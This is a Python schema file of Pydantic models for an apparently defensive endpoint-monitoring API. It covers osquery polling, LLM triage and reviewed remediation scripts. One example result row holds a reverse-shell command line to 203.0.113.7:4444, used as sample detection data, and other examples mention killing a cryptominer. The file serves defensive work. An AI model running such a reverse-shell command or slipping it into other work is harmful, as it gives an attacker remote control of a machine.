"""The shapes of the JSON that goes in and out of the API.

FastAPI uses these classes to check incoming requests and to build the
Swagger docs at http://localhost:8080/docs. If you want to add a field,
add it here first. The client's shapes come first, then the dashboard's.
"""

from datetime import datetime
from uuid import UUID
from typing import Annotated, Any, Literal

from pydantic import BaseModel, ConfigDict, Field, StringConstraints

NonBlank = Annotated[str, StringConstraints(strip_whitespace=True, min_length=1)]

OS = Literal["linux", "windows"]
Verdict = Literal["benign", "suspicious", "malicious"]


# ----- Who is calling (filled in by auth.py from the database) ----------------------


class Client(BaseModel):
    client_id: str
    os: OS
    hostname: str
    os_version: str | None = None  # the pretty name, e.g. "Ubuntu 24.04.1 LTS"


# ----- Registering a new client --------------------------------------------------


class RegisterRequest(BaseModel):
    model_config = ConfigDict(json_schema_extra={"examples": [
        {"hostname": "ubuntu-01", "os": "linux", "os_version": "Ubuntu 24.04.1 LTS"},
    ]})

    hostname: str
    os: OS
    os_version: str  # the "pretty name", e.g. "Ubuntu 24.04.1 LTS" or "Windows 11 Pro"


class RegisterResponse(BaseModel):
    client_id: str  # save this and send it as X-Client-Id on every request


# ----- What the client gets when it polls ---------------------------------------


class Query(BaseModel):
    """An osquery SQL query the client should run. From GET /api/v1/poll/queries."""

    model_config = ConfigDict(json_schema_extra={"examples": [
        {"name": "processes", "sql": "SELECT pid, parent, name, path, cmdline, uid, on_disk FROM processes"},
    ]})

    name: str  # short id, e.g. "processes"; the client sends it back with the rows
    sql: str


class Remediation(BaseModel):
    """An approved fix script the client should run. From GET /api/v1/poll/remediations."""

    model_config = ConfigDict(json_schema_extra={"examples": [
        {"id": 3, "script": "#!/usr/bin/env bash\necho 'Boombox test script'\n"},
    ]})

    id: int
    script: str  # multi-line: bash on Linux, PowerShell on Windows. Save it to a file and run the file


# ----- What the client sends back -----------------------------------------------


class RemediationResult(BaseModel):
    """The final result reported by the client that ran a delivered script."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "status": "failed",
        "exit_code": 1,
        "stdout": "Checking service status\nDiagnostic marker: \x00\n",
        "stderr": "Unable to stop example service\nPermission denied\n",
    }]})

    status: Literal["succeeded", "failed"]
    exit_code: int = Field(ge=-2147483648, le=2147483647, description="Signed 32-bit process exit code.")
    stdout: str = Field(description="Standard output. Newlines and NUL characters are preserved.")
    stderr: str = Field(description="Standard error. Newlines and NUL characters are preserved.")


class RemediationResultResponse(BaseModel):
    """The stored execution result and its original report time."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "id": 3,
        "execution_status": "failed",
        "exit_code": 1,
        "stdout": "Checking service status\nDiagnostic marker: \x00\n",
        "stderr": "Unable to stop example service\nPermission denied\n",
        "reported_at": "2026-12-29T15:30:00Z",
    }]})

    id: int
    execution_status: Literal["succeeded", "failed"]
    exit_code: int
    stdout: str
    stderr: str
    reported_at: datetime


class QueryResult(BaseModel):
    name: str  # the Query.name this result belongs to
    rows: list[dict[str, Any]] = []  # rows exactly as `osqueryi --json` prints them
    error: str | None = None  # set this instead of rows if the query failed


class Results(BaseModel):
    """The client doesn't say who it is in the body; that comes from auth.py."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "results": [
            {"name": "processes", "rows": [
                {"pid": "1020", "parent": "1", "name": "nginx", "path": "/usr/sbin/nginx", "cmdline": "nginx: worker process"},
                {"pid": "4242", "parent": "1020", "name": "bash", "path": "/usr/bin/bash",
                 "cmdline": "bash -c bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"},
            ]},
            {"name": "cron_jobs", "rows": []},
            {"name": "admin_users", "error": "osquery said: no such table"},
        ],
    }]})

    results: list[QueryResult]


# ----- What the pipeline produces -----------------------------------------------


class Finding(BaseModel):
    """One row the decision model didn't like."""

    query: str
    row: dict[str, Any]
    verdict: Literal["suspicious", "malicious"]
    confidence: float  # 0.0 - 1.0


class Decision(BaseModel):
    verdict: Verdict  # the worst verdict of all findings, or "benign"
    findings: list[Finding]


# ===== Dashboard ================================================================


class Health(BaseModel):
    status: Literal["ok", "degraded"]
    database: Literal["ok", "unreachable"]


class Endpoint(BaseModel):
    """A registered client, with the counts the dashboard uses to judge its health."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "client_id": "6f1c2b9e-1d2a-4c3b-9a7e-2f4d5e6a7b8c", "hostname": "ubuntu-01",
        "os": "linux Ubuntu 24.04.1 LTS", "os_type": "linux", "os_version": "Ubuntu 24.04.1 LTS",
        "last_seen": "2026-11-30T22:40:31Z", "status": "active",
        "event_count": 42, "events_24h": 12, "pending_critical": 0, "pending_high": 1,
        "pending_medium": 0, "pending_low": 0, "last_alert_at": "2026-11-30T22:39:51Z",
    }]})

    client_id: str
    hostname: str
    os: str | None  # os and os_version together, e.g. "linux Ubuntu 24.04.1 LTS"
    os_type: str | None  # the kind of client: "linux" or "windows"
    os_version: str | None  # e.g. "Ubuntu 24.04.1 LTS"
    last_seen: datetime | None
    status: Literal["active", "disabled"]  # disabled clients get a 403 on every request
    event_count: int  # every event saved for this client
    events_24h: int  # events in the last 24 hours
    pending_critical: int  # fix scripts waiting for review, by severity
    pending_high: int
    pending_medium: int
    pending_low: int
    last_alert_at: datetime | None  # when this client's newest fix script was written


class ClientStatus(BaseModel):
    client_id: str
    status: Literal["active", "disabled"]


class RemediationRecord(BaseModel):
    """A fix script as the dashboard sees it."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "id": 2, "event_id": 31, "title": "Check script execution on ubuntu-01",
        "summary": "Print a diagnostic message.",
        "proposed_script": "#!/usr/bin/env bash\necho 'hello'\n", "severity": "low",
        "status": "approved", "created_at": "2026-12-29T15:27:00Z", "reviewed_at": "2026-12-29T15:28:00Z",
        "reviewed_by": "operator", "client_id": "6f1c2b9e-1d2a-4c3b-9a7e-2f4d5e6a7b8c", "hostname": "ubuntu-01",
        "execution_status": "succeeded", "delivered_at": "2026-12-29T15:29:00Z",
        "reported_at": "2026-12-29T15:30:00Z", "exit_code": 0, "stdout": "hello\n", "stderr": "",
    }]})

    id: int
    event_id: int
    title: str
    summary: str | None
    proposed_script: str | None
    severity: str | None  # low, medium, high or critical
    status: str = Field(description=(
        "Review status is pending_review, approved, or denied. Legacy records can have "
        "status executed with a null execution_status because earlier versions did not collect client results."
    ))
    created_at: datetime | None
    reviewed_at: datetime | None
    reviewed_by: str | None
    client_id: str | None  # None if the client was deleted
    hostname: str | None
    judge_decision: Literal["approve", "needs_review"] | None = None  # the LLM judge's verdict (AI fixes only)
    judge_reason: str | None = None
    execution_status: Literal["delivered", "succeeded", "failed"] | None = None
    delivered_at: datetime | None = None
    reported_at: datetime | None = None
    exit_code: int | None = None
    stdout: str | None = None
    stderr: str | None = None


Severity = Literal["low", "medium", "high", "critical"]


class NewRemediation(BaseModel):
    """A fix script a person writes on the dashboard. Normally the pipeline writes them (remediation/save.py)."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "client_id": "6f1c2b9e-1d2a-4c3b-9a7e-2f4d5e6a7b8c", "title": "Kill reverse shell", "severity": "high",
        "summary": "bash connected to 203.0.113.7:4444",
        "proposed_script": "#!/usr/bin/env bash\npkill -f 203.0.113.7\n", "created_by": "andrew",
    }]})

    client_id: UUID  # the machine the script runs on
    title: NonBlank
    severity: Severity
    summary: str | None = None
    proposed_script: NonBlank
    created_by: str | None = None  # who wrote it; saved with the "manual" event


class CreatedRemediation(BaseModel):
    id: int
    status: Literal["pending_review"]


class ScriptEdit(BaseModel):
    model_config = ConfigDict(json_schema_extra={"examples": [
        {"proposed_script": "#!/usr/bin/env bash\npkill -f xmrig\n"},
    ]})

    proposed_script: str | None


class Review(BaseModel):
    model_config = ConfigDict(json_schema_extra={"examples": [{"reviewed_by": "andrew"}]})

    reviewed_by: NonBlank  # who approved or denied it


class ReviewResult(BaseModel):
    id: int
    status: Literal["approved", "denied"]
    reviewed_at: datetime
    reviewed_by: str


class DefaultQuery(BaseModel):
    """A ready-made query from the catalog in ingest/queries.py, offered on the dashboard."""

    model_config = ConfigDict(json_schema_extra={"examples": [{
        "name": "listening_ports", "sql": "SELECT pid, port, address FROM listening_ports",
        "description": "Ports this machine accepts connections on.", "add_on_register": False,
    }]})

    name: str
    sql: str
    description: str
    add_on_register: bool = False  # every new client gets this one


class ClientQuery(BaseModel):
    """One of a client's osquery queries. It runs them every poll while they're turned on."""

    query_id: int
    client_id: str
    query_name: str
    query_configuration: dict[str, Any]  # {"query": "<osquery SQL>", "source": "default" or "custom"}
    enabled: bool
    version: int  # goes up by 1 every time the query is changed
    created_at: datetime
    updated_at: datetime


class NewClientQuery(BaseModel):
    model_config = ConfigDict(json_schema_extra={"examples": [{
        "client_id": "6f1c2b9e-1d2a-4c3b-9a7e-2f4d5e6a7b8c", "query_name": "listening_ports",
        "query_configuration": {"query": "SELECT pid, port, address FROM listening_ports"}, "enabled": True,
    }]})

    client_id: UUID
    query_name: NonBlank  # the client sends this back as the result's name
    query_configuration: dict[str, Any]  # the osquery SQL in "query"; "source": "default" or "custom"
    enabled: bool = True


class CreatedClientQuery(BaseModel):
    query_id: int
    client_id: str


class ClientQueryEdit(BaseModel):
    model_config = ConfigDict(json_schema_extra={"examples": [{
        "query_name": "listening_ports_custom",
        "query_configuration": {"query": "SELECT pid, port FROM listening_ports", "source": "custom"}, "enabled": False,
    }]})

    query_configuration: dict[str, Any]
    enabled: bool
    query_name: NonBlank | None = None  # set to rename the query; names are unique per client


class Settings(BaseModel):
    model_config = ConfigDict(json_schema_extra={"examples": [{"auto_approve": False}]})

    auto_approve: bool  # approve fixes the LLM judge approves, without waiting for a person
    discord_notifications_enabled: bool = True
    discord_webhook_configured: bool = False  # availability only; never expose the URL


class SettingsUpdate(BaseModel):
    """Only supplied settings change, so independent switches cannot reset each other."""

    auto_approve: bool | None = None
    discord_notifications_enabled: bool | None = None


class UsageRow(BaseModel):
    purpose: str  # triage (Jev), fix (OpenAI) or judge (OpenAI)
    model: str
    calls: int
    input_tokens: int
    output_tokens: int
    cost_usd: float  # estimate, from the prices in usage.py


class UsageSummary(BaseModel):
    days: int
    total_cost_usd: float
    per_fix_usd: float | None  # OpenAI writing one fix + the judge grading it
    triage_per_client_hour_usd: float | None  # Jev, for one client during an hour it was running
    rows: list[UsageRow]
